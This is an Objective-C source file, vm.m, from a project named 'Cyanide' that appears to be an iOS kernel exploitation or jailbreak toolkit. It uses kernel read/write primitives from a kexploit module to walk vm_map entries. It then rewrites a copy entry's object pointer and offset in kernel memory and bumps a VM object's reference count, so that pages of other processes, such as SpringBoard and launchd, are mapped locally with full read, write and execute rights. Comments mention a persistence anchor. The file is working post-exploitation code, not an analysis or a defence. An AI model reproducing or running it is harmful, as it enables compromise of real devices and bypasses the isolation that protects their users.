//
//  vm.m
//  Cyanide
//
//  Created by seo on 3/29/26.
//

#import <Foundation/Foundation.h>
#import "RemoteCall.h"
#import "vm.h"
#import "../kexploit/krw.h"
#import "../kexploit/offsets.h"
#import "../kexploit/kutils.h"
#import "../kexploit/kexploit_opa334.h"
#import "../kexploit/terminus_backend.h"

#define VM_PAGE_PACKED_PTR_BITS                         31
#define VM_PAGE_PACKED_PTR_SHIFT                        6
#define VM_KERNEL_POINTER_SIGNIFICANT_BITS              38
#define PAGE_MASK_K         (PAGE_SIZE - 1ULL)

extern kern_return_t mach_vm_allocate(task_t task, mach_vm_address_t *addr, mach_vm_size_t size, int flags);
extern kern_return_t mach_vm_deallocate(task_t task, mach_vm_address_t addr, mach_vm_size_t size);
extern kern_return_t mach_vm_map(vm_map_t target_task, mach_vm_address_t *address, mach_vm_size_t size, mach_vm_offset_t mask, int flags, mem_entry_name_port_t object, memory_object_offset_t offset, boolean_t copy, vm_prot_t cur_protection, vm_prot_t max_protection, vm_inherit_t inheritance);

uint64_t vm_map_get_header(uint64_t vm_map_ptr)
{
    return vm_map_ptr + off_vm_map_hdr;
}

// Terminus H12 vm_map links are PAC-signed kernel pointers. xpaci alone can
// return only their low 40 bits (observed 0x8000000000 for
// 0xffffff8000000000), so decode with the Terminus 39-bit reconstruction.
static uint64_t vm_read_kernel_link(uint64_t addr)
{
    uint64_t raw = kread64(addr);
    uint64_t decoded = kutils_decode_kernel_ptr(raw);
    static int logged;
    if (terminus_backend_is_active() && logged < 8) {
        logged++;
        printf("[VM] link raw=%#llx decoded=%#llx at %#llx\n",
               raw, decoded, addr);
    }
    return decoded;
}

uint64_t vm_map_header_get_first_entry(uint64_t vm_header_ptr)
{
    return vm_read_kernel_link(vm_header_ptr + off_vm_map_header_links_next);
}

uint64_t vm_map_entry_get_next_entry(uint64_t vm_entry_ptr)
{
    return vm_read_kernel_link(vm_entry_ptr + off_vm_map_entry_links_next);
}

uint32_t vm_header_get_nentries(uint64_t vm_header_ptr)
{
    return kread32(vm_header_ptr + off_vm_map_header_nentries);
}

void vm_entry_get_range(uint64_t vm_entry_ptr, uint64_t *start_address_out, uint64_t *end_address_out)
{
    uint64_t range[2];
    kreadbuf(vm_entry_ptr + 0x10, &range[0], sizeof(range));
    if (start_address_out) *start_address_out = range[0];
    if (end_address_out) *end_address_out = range[1];
}

void vm_map_iterate_entries(uint64_t vm_map_ptr, void (^itBlock)(uint64_t start, uint64_t end, uint64_t entry, BOOL *stop))
{
    uint64_t header = vm_map_get_header(vm_map_ptr);
    uint64_t entry = vm_map_header_get_first_entry(header);
    uint64_t numEntries = vm_header_get_nentries(header);

    while (entry != 0 && numEntries > 0) {
        uint64_t start = 0, end = 0;
        vm_entry_get_range(entry, &start, &end);

        BOOL stop = NO;
        itBlock(start, end, entry, &stop);
        if (stop) break;

        entry = vm_map_entry_get_next_entry(entry);
        numEntries--;
    }
}

uint64_t vm_map_find_entry(uint64_t vm_map_ptr, uint64_t address)
{
    __block uint64_t found_entry = 0;
    vm_map_iterate_entries(vm_map_ptr, ^(uint64_t start, uint64_t end, uint64_t entry, BOOL *stop) {
        if (address >= start && address < end) {
            found_entry = entry;
            *stop = YES;
        }
    });
    return found_entry;
}

bool VM_PACKING_IS_BASE_RELATIVE(struct VmPackingParams *p)
{
    return (p->vmpp_bits + p->vmpp_shift) <= VM_KERNEL_POINTER_SIGNIFICANT_BITS;
}

uint64_t vm_unpack_pointer(uint64_t packed, struct VmPackingParams *params)
{
    if (!params->vmpp_base_relative)
    {
        int64_t addr = (int64_t)packed;
        addr <<= (64 - params->vmpp_bits);
        addr >>= (64 - params->vmpp_bits - params->vmpp_shift);
        return (uint64_t)addr;
    }
    if (packed)
    {
        return (packed << params->vmpp_shift) + params->vmpp_base;
    }
    return 0;
}

uint64_t vm_pack_pointer(uint64_t ptr, struct VmPackingParams *params)
{
    if (!params->vmpp_base_relative)
    {
        return ptr >> params->vmpp_shift;
    }
    if (ptr)
    {
        return (ptr - params->vmpp_base) >> params->vmpp_shift;
    }
    return 0;
}

uint64_t VME_OFFSET(uint64_t vme_offset_raw)
{
    return vme_offset_raw << 12;
}

struct VMObject vm_get_object(uint64_t map, uint64_t address)
{
    struct VMObject result = {0};
 
    uint64_t entryAddr = vm_map_find_entry(map, address);
    if (!entryAddr) {
        printf("[%s:%d] vm_map_find_entry failed\n", __FUNCTION__, __LINE__);
        return result;
    }
 
    struct vm_map_entry entry = {0};
    kreadbuf(entryAddr, &entry, sizeof(struct vm_map_entry));
 
    struct VmPackingParams params = {0};
    params.vmpp_base  = VM_MIN_KERNEL_ADDRESS;
    params.vmpp_bits  = VM_PAGE_PACKED_PTR_BITS;
    params.vmpp_shift = VM_PAGE_PACKED_PTR_SHIFT;
    params.vmpp_base_relative = VM_PACKING_IS_BASE_RELATIVE(&params) ? 1 : 0;
 
    uint32_t vme_object = 0;
    uint64_t vme_raw = 0;
    uint64_t vmeObject = 0;
    if (off_vm_map_entry_vme_object_or_delta == 0x28) {
        // 13432: entry+0x28 is a 64-bit tagged word (kind:2/value:62):
        // tag 0 = direct vm_object*, 3 = submap*, 1/2 = sentinel objects,
        // raw 0 = VM_OBJECT_NULL (unfaulted anonymous). Evidence: device
        // kernelcache ObjC encoding ^{vm_map_entry=...{?=b2b62}...} and
        // vm_map_copyout disasm (ldr x8,[entry,#0x28]; and w9,x8,#3;
        // cmp #2/#1; else and x26,x8,#~3). The packed-u32 path below is
        // the <=12377 generation (object_or_delta@+0x2c/+0x3c).
        vme_raw = kread64(entryAddr + off_vm_map_entry_vme_object_or_delta);
        if (vme_raw != 0 && (vme_raw & 3ULL) == 0) vmeObject = vme_raw & ~3ULL;
    } else {
        vme_object = kread32(entryAddr + off_vm_map_entry_vme_object_or_delta);
        vmeObject = vm_unpack_pointer((uint64_t)vme_object, &params);
    }
    static int objectLogCount;
    if (terminus_backend_is_active() && objectLogCount < 8) {
        objectLogCount++;
        printf("[VM] object user=%#llx entry=%#llx range=[%#llx,%#llx) "
               "packed=%#x raw=%#llx object=%#llx base=%#llx\n",
               address, entryAddr,
               (unsigned long long)entry.links.start,
               (unsigned long long)entry.links.end,
               vme_object, (unsigned long long)vme_raw, vmeObject, VM_MIN_KERNEL_ADDRESS);
    }
    if (!is_kaddr_valid(vmeObject)) {
        printf("[%s:%d] invalid VM object 0x%llx for user address 0x%llx\n",
               __FUNCTION__, __LINE__,
               (unsigned long long)vmeObject,
               (unsigned long long)address);
        return result;
    }
 
    uint64_t vme_offset_raw = kread64(entryAddr + off_vm_map_entry_vme_alias) >> 12; // alias word: alias:12 | offset:52
    uint64_t objectOffs = VME_OFFSET(vme_offset_raw);
 
    uint64_t entryOffs = address - entry.links.start + objectOffs;
 
    result.vmAddress    = address;
    result.address      = vmeObject;
    result.objectOffset = objectOffs;
    result.entryOffset  = entryOffs;
 
    return result;
}
 

static struct VMShmem vm_create_shmem_with_object_len(struct VMObject *object, uint64_t len, bool capToObject);

struct VMShmem vm_create_shmem_with_object(struct VMObject *object)
{
    return vm_create_shmem_with_object_len(object, PAGE_SIZE, true);
}

// As above, for `len` bytes (a page multiple) instead of one page.
// capToObject: keep the mapping inside the size the object reports. Off only
// for a caller that knows the range is valid from elsewhere: a vnode object
// can report far less than its file (SFUI.ttf: 16 KB for 8.3 MB) while every
// page of it faults in fine through the file's own mapping.
static struct VMShmem vm_create_shmem_with_object_len(struct VMObject *object, uint64_t len, bool capToObject)
{
    struct VMShmem shmem = {0};
    if (!object || !is_kaddr_valid(object->address)) {
        printf("[%s:%d] invalid VM object 0x%llx\n",
               __FUNCTION__, __LINE__,
               object ? (unsigned long long)object->address : 0);
        return shmem;
    }
    
    uint64_t objectSize = mach_vm_round_page(
        kread64(object->address + off_vm_object_vo_un1_vou_size));

    // The local region is scaffolding, not a copy. All that is ever mapped is a
    // single page, at object->entryOffset (see the mach_vm_map below) -- the
    // allocation only has to be long enough for the named entry's range to
    // contain that page. Sizing it to the whole remote object made mapping a
    // page of the dyld shared cache ask for an 8 GB local allocation, which
    // cannot be satisfied; that is why the launchd persistence anchor failed
    // every time on iOS 17 while SpringBoard, whose objects are small, worked.
    uint64_t roundedSize = mach_vm_round_page(object->entryOffset + len);
    if (capToObject && objectSize && roundedSize > objectSize) roundedSize = objectSize;
 
    mach_vm_address_t localAddr = 0;
    kern_return_t ret = mach_vm_allocate(mach_task_self_, &localAddr, roundedSize, VM_FLAGS_ANYWHERE);
    if (ret != KERN_SUCCESS) {
        // Should now be rare: the allocation is sized to the mapped page, not
        // the whole object. Keep the detail in case it ever fails again.
        printf("[%s:%d] mach_vm_allocate failed: %s (vmAddr=%#llx object=%#llx "
               "alloc=%#llx (object=%#llx) objectOffset=%#llx entryOffset=%#llx)\n",
               __FUNCTION__, __LINE__, mach_error_string(ret),
               (unsigned long long)object->vmAddress,
               (unsigned long long)object->address,
               (unsigned long long)roundedSize,
               (unsigned long long)objectSize,
               (unsigned long long)object->objectOffset,
               (unsigned long long)object->entryOffset);
        return shmem;
    }
 
    mach_port_t memoryObject = MACH_PORT_NULL;
    memory_object_size_t entrySize = roundedSize;
    ret = mach_make_memory_entry_64(mach_task_self_, &entrySize, (memory_object_offset_t)localAddr, VM_PROT_READ | VM_PROT_WRITE, &memoryObject, MACH_PORT_NULL);
    if (ret != KERN_SUCCESS) {
        printf("[%s:%d] mach_make_memory_entry_64 failed: %s\n", __FUNCTION__, __LINE__, mach_error_string(ret));
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
 
    // Each hop below feeds the next read and, ultimately, the ref_count bump
    // and the zone-element write at nextAddr. A failed read zero-fills, so an
    // unchecked chain would end in a write through a garbage pointer. Validate
    // every hop and back out (releasing the entry and the scaffolding) instead.
    uint64_t shmemNamedEntry = task_get_ipc_port_kobject(task_self(), memoryObject);
    if (!is_kaddr_valid(shmemNamedEntry)) {
        printf("[%s:%d] invalid named entry %#llx\n", __FUNCTION__, __LINE__,
               (unsigned long long)shmemNamedEntry);
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
    uint64_t shmemVMCopyAddr = kread64(shmemNamedEntry + off_vm_named_entry_backing_copy);
    if (!is_kaddr_valid(shmemVMCopyAddr)) {
        printf("[%s:%d] invalid backing copy %#llx\n", __FUNCTION__, __LINE__,
               (unsigned long long)shmemVMCopyAddr);
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
    // First entry of the ENTRY_LIST copy = hdr.links.next. vm_map_copy.hdr
    // sits at +24 (type/flags/orig_range/offset/size preamble), same numeric
    // offset as _vm_map.hdr. (Old code read copy+off_vm_named_entry_size,
    // i.e. hdr.links.prev -- only equal to next for a single-entry list.)
    uint64_t nextAddr        = kread_access_ptr(shmemVMCopyAddr + off_vm_map_hdr + off_vm_map_entry_links_next);
    if (!is_kaddr_valid(nextAddr) ||
        (nextAddr & 0x0000ffffffffffffULL) == ((shmemVMCopyAddr + off_vm_map_hdr) & 0x0000ffffffffffffULL)) {
        printf("[%s:%d] invalid copy entry %#llx\n", __FUNCTION__, __LINE__,
               (unsigned long long)nextAddr);
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
 
    // Fields via globals (local struct vm_map_entry is main-mirror):
    // <=12377 packed entry: ctx word u32 at object-4 (vme_ctx_is_sub_map =
    // bit1); flags word u64 at alias+8 (vme_kernel_object = bit30, arm64e
    // tally). 13432 tagged entry: object word u64 at +0x28 (tag check below).
    // A failed read zero-fills, and zeros pass the submap/kernel-object check
    // below -- then the patched copy would be written back over the real
    // entry. Bail out unless every read succeeded.
    const bool taggedEntry = (off_vm_map_entry_vme_object_or_delta == 0x28);
    uint64_t errorsBefore = krw_op_error_count();
    uint32_t entryCtx   = taggedEntry ? 0 : kread32(nextAddr + off_vm_map_entry_vme_object_or_delta - 4);
    uint64_t entryFlags = kread64(nextAddr + off_vm_map_entry_vme_alias + 8);
    uint64_t entryRaw   = taggedEntry ? kread64(nextAddr + off_vm_map_entry_vme_object_or_delta) : 0;
    if (krw_op_error_count() != errorsBefore) {
        printf("[%s:%d] copy entry read failed at %#llx — not mapping\n", __FUNCTION__, __LINE__,
               (unsigned long long)nextAddr);
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
    
 
    // Tagged (13432): patch only a direct-object entry (raw!=0, tag 0);
    // submap (3), sentinels (1/2) and VM_OBJECT_NULL (raw 0) are refused.
    // Packed generations: ctx bit1 = is_sub_map, flags bit30 = kernel_object.
    bool badEntry = taggedEntry ? !(entryRaw != 0 && (entryRaw & 3ULL) == 0)
                                : (((entryFlags >> 30) & 1) || ((entryCtx >> 1) & 1));
    if (badEntry) {
        printf("[%s:%d] Entry cannot be a submap or kernel object\n", __FUNCTION__, __LINE__);
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
 
    struct VmPackingParams params = {0};
    params.vmpp_base  = VM_MIN_KERNEL_ADDRESS;
    params.vmpp_bits  = VM_PAGE_PACKED_PTR_BITS;
    params.vmpp_shift = VM_PAGE_PACKED_PTR_SHIFT;
    params.vmpp_base_relative = VM_PACKING_IS_BASE_RELATIVE(&params) ? 1 : 0;
    uint64_t packedPointer = vm_pack_pointer(object->address, &params);
 
    // Account for the extra reference the patched copy entry below is about to
    // hold on this object. The kernel keeps its page accounting in the same
    // 32-byte write window, so bump the count only while it is holding still --
    // see kadjust32_stable(). If it will not settle, back out instead of
    // guessing: a ref_count left too low frees the object out from under
    // whoever else has it mapped.
    if (!kadjust32_stable(object->address + off_vm_object_ref_count,
                          +1, NULL, NULL)) {
        printf("[%s:%d] refusing to map: ref_count at %#llx would not settle\n",
               __FUNCTION__, __LINE__,
               (unsigned long long)(object->address + off_vm_object_ref_count));
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
    
    // Targeted field writes (whole-struct write would stamp main-mirror
    // bytes over the shipped entry): object word at
    // off_vm_map_entry_vme_object_or_delta (13432: u64 tagged pointer,
    // tag 0; <=12377: packed u32), offset in alias word bits63:12
    // (alias bits11:0 preserved).
    uint64_t werrBefore = krw_op_error_count();
    if (taggedEntry) {
        kwrite64(nextAddr + off_vm_map_entry_vme_object_or_delta, object->address & ~3ULL);
    } else {
        kwrite32(nextAddr + off_vm_map_entry_vme_object_or_delta, (uint32_t)packedPointer);
    }
    {
        uint64_t aw = kread64(nextAddr + off_vm_map_entry_vme_alias);
        aw = (aw & 0xfffULL) | ((object->objectOffset & ((1ULL << 52) - 1)) << 12);
        kwrite64(nextAddr + off_vm_map_entry_vme_alias, aw);
    }
    if (krw_op_error_count() != werrBefore) {
        // Don't map it. The reference taken above is deliberately KEPT: the
        // entry may already point at the object (partial write), and dropping
        // the reference could free the object under it. A leaked reference
        // is harmless; a missing one is a use-after-free.
        printf("[%s:%d] copy entry write failed at %#llx — not mapping\n", __FUNCTION__, __LINE__,
               (unsigned long long)nextAddr);
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
 
    mach_vm_address_t mappedAddr = 0;
    vm_prot_t curProt = VM_PROT_ALL | VM_PROT_IS_MASK;
    vm_prot_t maxProt = VM_PROT_ALL | VM_PROT_IS_MASK;
 
    ret = mach_vm_map(mach_task_self_, &mappedAddr, len, 0,
                       VM_FLAGS_ANYWHERE, memoryObject,
                       (memory_object_offset_t)object->entryOffset,
                       FALSE, curProt, maxProt, VM_INHERIT_NONE);
    if (ret != KERN_SUCCESS) {
        printf("[%s:%d] mach_vm_map failed: %s (len=%#llx entryOffset=%#llx entry=%#llx object size=%#llx)\n",
               __FUNCTION__, __LINE__, mach_error_string(ret), (unsigned long long)len,
               (unsigned long long)object->entryOffset, (unsigned long long)roundedSize, (unsigned long long)objectSize);
        mappedAddr = 0;
    }
 
    ret = mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
    if (ret != KERN_SUCCESS)
        printf("[%s:%d] mach_vm_deallocate failed: %s\n", __FUNCTION__, __LINE__, mach_error_string(ret));
 
    shmem.port          = (uint64_t)memoryObject;
    shmem.remoteAddress = object->vmAddress;
    shmem.localAddress  = (uint64_t)mappedAddr;
    shmem.used          = (mappedAddr != 0);
 
    return shmem;
}

struct VMShmem vm_map_remote_page(uint64_t vmMap, uint64_t address)
{
    struct VMShmem shmem = {0};
    struct VMObject vmObject = vm_get_object(vmMap, address);
    if (!vmObject.address)
    {
        printf("[%s:%d] Failed to get VM object for 0x%llx\n", __FUNCTION__, __LINE__, (unsigned long long)address);
        return shmem;
    }
 
    return vm_create_shmem_with_object(&vmObject);
}

// Entry facts for walking another task's map without re-searching it per
// page (vm_map_remote_page looks the address up from the first entry every
// time). NO when the entry can't be read.
bool vm_map_entry_info(uint64_t entryAddr, struct VMEntryInfo *out)
{
    if (!out || !is_kaddr_valid(entryAddr)) return false;
    struct vm_map_entry entry = {0};
    uint64_t errorsBefore = krw_op_error_count();
    kreadbuf(entryAddr, &entry, sizeof(entry));
    if (krw_op_error_count() != errorsBefore) return false;
    struct VmPackingParams params = {0};
    params.vmpp_base  = VM_MIN_KERNEL_ADDRESS;
    params.vmpp_bits  = VM_PAGE_PACKED_PTR_BITS;
    params.vmpp_shift = VM_PAGE_PACKED_PTR_SHIFT;
    params.vmpp_base_relative = VM_PACKING_IS_BASE_RELATIVE(&params) ? 1 : 0;
    out->start = entry.links.start;
    out->end = entry.links.end;
    uint64_t entryRaw = 0;
    if (off_vm_map_entry_vme_object_or_delta == 0x28) {
        // 13432 tagged word: tag 3 = submap, tag 0 = direct object.
        entryRaw = kread64(entryAddr + off_vm_map_entry_vme_object_or_delta);
        out->isSubmap = ((entryRaw & 3ULL) == 3ULL);
    } else {
        out->isSubmap = (kread32(entryAddr + off_vm_map_entry_vme_object_or_delta - 4) >> 1) & 1; // ctx word (object-4) bit1 = vme_ctx_is_sub_map
    }
    {
        uint64_t flagsWord = kread64(entryAddr + off_vm_map_entry_vme_alias + 8);
        if (krw_op_error_count() != errorsBefore) return false;
        out->protection = (uint32_t)((flagsWord >> 4) & 0x7); // protection:3 bits4-6 (13432 confirmed: vm_map_copyout ubfx w5,w9,#4,#3 on flags@+0x38; 12377/main packing puts it at bit7)
    }
    out->offset = VME_OFFSET(kread64(entryAddr + off_vm_map_entry_vme_alias) >> 12);
    if (off_vm_map_entry_vme_object_or_delta == 0x28) {
        out->object = (!out->isSubmap && entryRaw != 0 && (entryRaw & 3ULL) == 0) ? (entryRaw & ~3ULL) : 0;
    } else {
        out->object = out->isSubmap ? 0 : vm_unpack_pointer((uint64_t)kread32(entryAddr + off_vm_map_entry_vme_object_or_delta), &params);
    }
    if (out->object && !is_kaddr_valid(out->object)) out->object = 0;
    return true;
}

struct VMShmem vm_map_object_range(uint64_t object, uint64_t objectOffset, uint64_t len)
{
    // Absolute object offset with a zero entry offset: the copy entry is
    // patched with vme_offset = objectOffset (0 here), so the mapping offset
    // alone selects the bytes.
    struct VMObject o = { .vmAddress = 0, .address = object, .objectOffset = 0, .entryOffset = objectOffset };
    return vm_create_shmem_with_object_len(&o, len, true);
}

struct VMShmem vm_map_file_object_range(uint64_t object, uint64_t objectOffset, uint64_t len)
{
    struct VMObject o = { .vmAddress = 0, .address = object, .objectOffset = 0, .entryOffset = objectOffset };
    return vm_create_shmem_with_object_len(&o, len, false);
}

void vm_shmem_release(struct VMShmem *shmem, uint64_t len)
{
    if (!shmem) return;
    if (shmem->localAddress) mach_vm_deallocate(mach_task_self_, (mach_vm_address_t)shmem->localAddress, len);
    if (shmem->port) mach_port_deallocate(mach_task_self_, (mach_port_name_t)shmem->port);
    memset(shmem, 0, sizeof(*shmem));
}

